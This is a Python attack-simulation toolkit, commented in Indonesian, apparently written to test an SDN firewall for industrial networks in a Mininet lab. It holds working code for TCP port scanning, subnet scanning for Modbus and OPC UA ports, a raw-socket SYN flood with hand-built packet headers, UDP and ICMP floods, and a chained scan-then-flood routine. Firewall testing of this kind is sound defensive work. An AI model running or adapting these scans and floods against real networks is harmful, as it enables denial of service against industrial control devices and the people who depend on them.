#!/usr/bin/env python3
"""
attack_tools.py
---------------
Script simulasi serangan untuk pengujian Purdue SDN Firewall.
Berdasarkan ancaman yang dibahas dalam Tsuchiya et al. (2018) Section 2.4.1.

PENGGUNAAN (dari Mininet CLI):
  mininet> h12 python3 attack_tools.py port_scan  --target 10.0.2.2
  mininet> h12 python3 attack_tools.py port_scan  --target 10.0.2.2 --range 1-1024
  mininet> h12 python3 attack_tools.py syn_flood  --target 10.0.2.2 --port 502 --count 2000
  mininet> h12 python3 attack_tools.py udp_flood  --target 10.0.3.7 --port 4840 --count 2000
  mininet> h12 python3 attack_tools.py icmp_flood --target 10.0.2.2 --count 500
  mininet> h12 python3 attack_tools.py multi_scan --subnet 10.0.2 --ports 502,4840,80,443,22,23

CATATAN: Hanya untuk dijalankan di lingkungan Mininet lab/simulasi.
"""

import socket
import time
import sys
import argparse
import struct
import os
import random


# =============================================================================
# Utilities
# =============================================================================

def log(tag, msg):
    ts = time.strftime("%H:%M:%S")
    print("[{}][{}] {}".format(ts, tag, msg))


def print_summary(label, sent, blocked, elapsed):
    print()
    print("=" * 55)
    print("  {} — Summary".format(label))
    print("  Sent    : {}".format(sent))
    print("  Blocked : {} ({:.1f}%)".format(
        blocked, 100.0 * blocked / sent if sent else 0))
    print("  Elapsed : {:.2f}s".format(elapsed))
    print("  Rate    : {:.0f} pkt/s".format(sent / elapsed if elapsed > 0 else 0))
    print("=" * 55)
    print()


# =============================================================================
# 1. PORT SCAN — Simulasi SHODAN-style reconnaissance
#
# Tujuan: memicu temporal filter (packet rate exceeded) sebelum
#         berhasil memetakan layanan yang terbuka.
# Firewall response yang diharapkan:
#   - Paket awal (< MAX_PACKETS_PER_WINDOW) -> ke controller -> BLOCK spatial
#     jika dari attacker / port tidak di whitelist
#   - Paket selanjutnya dalam window yang sama -> BLOCK temporal (rate limit)
# =============================================================================

def port_scan(target, port_start=1, port_end=1024, timeout=0.3, delay=0):
    """
    TCP Connect scan ke rentang port pada satu target.
    Mencetak port terbuka, tertutup, dan yang di-filter (timeout = firewall drop).
    """
    log("SCAN", "Starting TCP port scan: {} ports {}-{}".format(
        target, port_start, port_end))
    log("SCAN", "Timeout per port: {}s  Delay: {}s".format(timeout, delay))
    print()

    open_ports    = []
    closed_ports  = []
    filtered_ports = []   # timeout = kemungkinan di-drop firewall
    start = time.time()

    for port in range(port_start, port_end + 1):
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(timeout)
        try:
            s.connect((target, port))
            open_ports.append(port)
            log("SCAN", "  PORT {:5d}  OPEN".format(port))
        except socket.timeout:
            filtered_ports.append(port)
            if port % 100 == 0:
                log("SCAN", "  PORT {:5d}  FILTERED (firewall drop suspected)".format(port))
        except ConnectionRefusedError:
            closed_ports.append(port)
        except Exception as e:
            filtered_ports.append(port)
        finally:
            s.close()

        if delay > 0:
            time.sleep(delay)

    elapsed = time.time() - start
    print()
    print("=" * 55)
    print("  Port Scan Result: {}".format(target))
    print("  Open     : {} — {}".format(len(open_ports), open_ports[:20]))
    print("  Closed   : {}".format(len(closed_ports)))
    print("  Filtered : {} (drop by firewall)".format(len(filtered_ports)))
    print("  Elapsed  : {:.2f}s".format(elapsed))
    print("=" * 55)
    return open_ports, filtered_ports


def multi_scan(subnet, ports, timeout=0.3):
    """
    Scan beberapa host dalam satu subnet pada port-port ICS tertentu.
    Meniru SHODAN mencari perangkat Modbus/OPC UA yang terekspos.
    """
    target_ports = [int(p) for p in ports.split(",")]
    hosts = ["{}.{}".format(subnet, i) for i in range(1, 255)]

    log("MULTI", "Scanning subnet {}.0/24 for ICS ports: {}".format(
        subnet, target_ports))
    log("MULTI", "Targets: {} hosts".format(len(hosts)))
    print()

    found = []
    start = time.time()

    for host in hosts:
        for port in target_ports:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(timeout)
            try:
                s.connect((host, port))
                log("MULTI", "  FOUND {}:{} OPEN".format(host, port))
                found.append((host, port))
            except socket.timeout:
                pass   # filtered — firewall drop
            except ConnectionRefusedError:
                pass   # closed
            except OSError:
                pass   # host unreachable
            finally:
                s.close()

    elapsed = time.time() - start
    print()
    print("=" * 55)
    print("  Multi Scan Result: {}.0/24".format(subnet))
    print("  ICS ports found : {}".format(found))
    print("  Elapsed         : {:.2f}s".format(elapsed))
    print("=" * 55)
    return found


# =============================================================================
# 2. SYN FLOOD — TCP flooding ke port ICS
#
# Mengirim banyak paket TCP SYN ke satu target:port.
# Tujuan: memenuhi connection table, menyebabkan DoS pada PLC/HMI.
#
# Firewall response yang diharapkan:
#   - Koneksi pertama -> spatial check -> BLOCK (attacker / port non-whitelist)
#     jika BLOCK: DROP flow permanen dipasang, semua paket berikutnya
#     di-drop langsung oleh switch tanpa ke controller.
#   - Jika ALLOW (zona dan port valid): temporal rate limit akan memblokir
#     setelah MAX_PACKETS_PER_WINDOW terlampaui.
# =============================================================================

def syn_flood(target, port, count=2000, delay=0.001):
    """
    TCP SYN flood menggunakan raw socket.
    Membutuhkan root (sudo).
    Jika raw socket tidak tersedia, fallback ke connect flood.
    """
    log("FLOOD", "Starting SYN flood: {}:{} x{} delay={}s".format(
        target, port, count, delay))

    sent    = 0
    blocked = 0
    start   = time.time()
    report_every = max(1, count // 10)

    # Coba raw socket dulu (perlu root)
    try:
        _syn_flood_raw(target, port, count, delay)
        return
    except PermissionError:
        log("FLOOD", "Raw socket denied — falling back to connect flood")

    # Fallback: connect flood (tidak perlu raw socket)
    for i in range(count):
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(0.05)
        try:
            s.connect((target, port))
            sent += 1
        except socket.timeout:
            blocked += 1   # firewall drop (timeout)
            sent += 1
        except ConnectionRefusedError:
            sent += 1      # reached host, port closed
        except OSError:
            blocked += 1
            sent += 1
        finally:
            s.close()

        if (i + 1) % report_every == 0:
            elapsed = time.time() - start
            log("FLOOD", "  [{}/{}] blocked={} rate={:.0f}pkt/s".format(
                i + 1, count, blocked, sent / elapsed if elapsed > 0 else 0))

        if delay > 0:
            time.sleep(delay)

    elapsed = time.time() - start
    print_summary("SYN Flood {}:{}".format(target, port), sent, blocked, elapsed)


def _syn_flood_raw(target, port, count, delay):
    """Raw TCP SYN flood (butuh root/CAP_NET_RAW)."""
    import fcntl

    s = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_TCP)
    s.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)

    dst_ip = socket.inet_aton(target)
    sent   = 0
    blocked = 0
    start  = time.time()
    report_every = max(1, count // 10)

    for i in range(count):
        # Buat IP + TCP header sederhana
        src_ip  = socket.inet_aton("10.0.4.12")
        src_port = random.randint(1024, 65535)
        seq      = random.randint(0, 2**32 - 1)

        # TCP header (tanpa options)
        tcp_header = struct.pack(
            "!HHIIBBHHH",
            src_port,   # source port
            port,       # dest port
            seq,        # sequence number
            0,          # ack number
            5 << 4,     # data offset (5 * 4 = 20 bytes)
            0x02,       # flags: SYN
            65535,      # window size
            0,          # checksum (kernel akan mengisi)
            0,          # urgent pointer
        )

        # IP header
        ip_header = struct.pack(
            "!BBHHHBBH4s4s",
            0x45,       # version + IHL
            0,          # DSCP + ECN
            40,         # total length (20 IP + 20 TCP)
            random.randint(0, 65535),  # ID
            0,          # flags + fragment offset
            64,         # TTL
            socket.IPPROTO_TCP,
            0,          # checksum (kernel isi)
            src_ip,
            dst_ip,
        )

        try:
            s.sendto(ip_header + tcp_header, (target, 0))
            sent += 1
        except OSError:
            blocked += 1
            sent += 1

        if (i + 1) % report_every == 0:
            elapsed = time.time() - start
            log("FLOOD", "  [{}/{}] raw SYN sent={} rate={:.0f}pkt/s".format(
                i + 1, count, sent, sent / elapsed if elapsed > 0 else 0))

        if delay > 0:
            time.sleep(delay)

    s.close()
    elapsed = time.time() - start
    print_summary("RAW SYN Flood {}:{}".format(target, port), sent, blocked, elapsed)


# =============================================================================
# 3. UDP FLOOD — Flooding ke port OPC UA / Modbus
#
# UDP lebih efisien untuk flooding karena tidak perlu handshake.
# Relevan untuk protokol ICS yang menggunakan UDP (beberapa vendor OPC UA,
# DNP3, EtherNet/IP I/O).
# =============================================================================

def udp_flood(target, port, count=2000, payload_size=512, delay=0.001):
    """
    UDP flood ke target:port dengan payload random.
    """
    log("FLOOD", "Starting UDP flood: {}:{} x{} payload={}B".format(
        target, port, count, payload_size))

    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    payload = os.urandom(payload_size)

    sent    = 0
    blocked = 0
    start   = time.time()
    report_every = max(1, count // 10)

    for i in range(count):
        try:
            s.sendto(payload, (target, port))
            sent += 1
        except OSError as e:
            blocked += 1
            sent += 1

        if (i + 1) % report_every == 0:
            elapsed = time.time() - start
            log("FLOOD", "  [{}/{}] sent={} blocked={} rate={:.0f}pkt/s".format(
                i + 1, count, sent, blocked,
                sent / elapsed if elapsed > 0 else 0))

        if delay > 0:
            time.sleep(delay)

    s.close()
    elapsed = time.time() - start
    print_summary("UDP Flood {}:{}".format(target, port), sent, blocked, elapsed)


# =============================================================================
# 4. ICMP FLOOD (Ping Flood)
#
# Ping flood klasik. Pada jaringan ICS, ICMP digunakan untuk monitoring
# ketersediaan perangkat — flooding ICMP bisa menyembunyikan status
# perangkat atau menghabiskan bandwidth.
# =============================================================================

def icmp_flood(target, count=500, delay=0.002):
    """
    ICMP flood menggunakan subprocess ping -f (flood mode).
    Membutuhkan root untuk -f flag.
    Fallback ke ping biasa tanpa -f jika tidak ada hak.
    """
    import subprocess

    log("FLOOD", "Starting ICMP flood: {} x{}".format(target, count))

    start = time.time()

    # Coba flood mode (butuh root)
    try:
        result = subprocess.run(
            ["ping", "-f", "-c", str(count), "-q", target],
            capture_output=True, text=True, timeout=60
        )
        output = result.stdout + result.stderr
    except subprocess.TimeoutExpired:
        output = "timeout"
    except Exception:
        # Fallback: ping normal
        result = subprocess.run(
            ["ping", "-c", str(count), "-i", str(delay), "-q", target],
            capture_output=True, text=True, timeout=120
        )
        output = result.stdout + result.stderr

    elapsed = time.time() - start

    print()
    print("=" * 55)
    print("  ICMP Flood Result: {}".format(target))
    print(output.strip())
    print("  Elapsed: {:.2f}s".format(elapsed))
    print("=" * 55)


# =============================================================================
# 5. KOMBINASI: Reconnaissance + Exploit simulation
#
# Urutan serangan realistis:
#   1. Scan subnet untuk temukan perangkat ICS
#   2. Identifikasi port terbuka (Modbus, OPC UA)
#   3. Flood port yang ditemukan
# =============================================================================

def full_attack_simulation(target_subnet, target_host, ics_port):
    """
    Simulasi serangan lengkap: scan -> identify -> flood.
    """
    log("ATTACK", "Starting full attack simulation")
    log("ATTACK", "Phase 1: Subnet reconnaissance")
    print()

    # Phase 1: Scan
    found = multi_scan(target_subnet, "{},22,23,80,502,4840".format(ics_port))
    time.sleep(1)

    # Phase 2: Targeted scan
    log("ATTACK", "Phase 2: Targeted port scan on {}".format(target_host))
    open_ports, filtered = port_scan(target_host, 1, 1024)
    time.sleep(1)

    # Phase 3: Flood pada port yang ditemukan / dicurigai
    log("ATTACK", "Phase 3: Flooding {}:{}".format(target_host, ics_port))
    syn_flood(target_host, ics_port, count=1000, delay=0.001)


# =============================================================================
# CLI
# =============================================================================

def main():
    parser = argparse.ArgumentParser(
        description="Purdue SDN Firewall — Attack Simulation Tools",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Contoh penggunaan dari Mininet CLI:
  mininet> h12 python3 attack_tools.py port_scan  --target 10.0.2.2
  mininet> h12 python3 attack_tools.py port_scan  --target 10.0.2.2 --range 1-1024
  mininet> h12 python3 attack_tools.py syn_flood  --target 10.0.2.2 --port 502 --count 2000
  mininet> h12 python3 attack_tools.py udp_flood  --target 10.0.3.7 --port 4840 --count 2000
  mininet> h12 python3 attack_tools.py icmp_flood --target 10.0.2.2 --count 500
  mininet> h12 python3 attack_tools.py multi_scan --subnet 10.0.2 --ports 502,4840,80,22
  mininet> h12 python3 attack_tools.py full_attack --subnet 10.0.2 --target 10.0.2.2 --port 502
        """
    )

    subparsers = parser.add_subparsers(dest="command")

    # port_scan
    p = subparsers.add_parser("port_scan", help="TCP connect scan ke satu target")
    p.add_argument("--target", required=True)
    p.add_argument("--range", default="1-1024",
                   help="Rentang port, contoh: 1-1024 atau 400-5000")
    p.add_argument("--timeout", type=float, default=0.3)
    p.add_argument("--delay",   type=float, default=0,
                   help="Delay antar port (detik). 0 = secepat mungkin")

    # multi_scan
    p = subparsers.add_parser("multi_scan", help="Scan subnet untuk port ICS tertentu")
    p.add_argument("--subnet", required=True, help="Contoh: 10.0.2")
    p.add_argument("--ports",  default="502,4840,44818,102,80,443",
                   help="Comma-separated port list")
    p.add_argument("--timeout", type=float, default=0.3)

    # syn_flood
    p = subparsers.add_parser("syn_flood", help="TCP SYN flood ke target:port")
    p.add_argument("--target", required=True)
    p.add_argument("--port",   type=int, required=True)
    p.add_argument("--count",  type=int, default=2000)
    p.add_argument("--delay",  type=float, default=0.001)

    # udp_flood
    p = subparsers.add_parser("udp_flood", help="UDP flood ke target:port")
    p.add_argument("--target", required=True)
    p.add_argument("--port",   type=int, required=True)
    p.add_argument("--count",  type=int, default=2000)
    p.add_argument("--size",   type=int, default=512, help="Payload size (bytes)")
    p.add_argument("--delay",  type=float, default=0.001)

    # icmp_flood
    p = subparsers.add_parser("icmp_flood", help="ICMP ping flood")
    p.add_argument("--target", required=True)
    p.add_argument("--count",  type=int, default=500)
    p.add_argument("--delay",  type=float, default=0.002)

    # full_attack
    p = subparsers.add_parser("full_attack",
                               help="Simulasi serangan lengkap: scan + flood")
    p.add_argument("--subnet", required=True, help="Contoh: 10.0.2")
    p.add_argument("--target", required=True)
    p.add_argument("--port",   type=int, required=True)

    args = parser.parse_args()

    if args.command == "port_scan":
        start_port, end_port = map(int, args.range.split("-"))
        port_scan(args.target, start_port, end_port, args.timeout, args.delay)

    elif args.command == "multi_scan":
        multi_scan(args.subnet, args.ports, args.timeout)

    elif args.command == "syn_flood":
        syn_flood(args.target, args.port, args.count, args.delay)

    elif args.command == "udp_flood":
        udp_flood(args.target, args.port, args.count, args.size, args.delay)

    elif args.command == "icmp_flood":
        icmp_flood(args.target, args.count, args.delay)

    elif args.command == "full_attack":
        full_attack_simulation(args.subnet, args.target, args.port)

    else:
        parser.print_help()


if __name__ == "__main__":
    main()
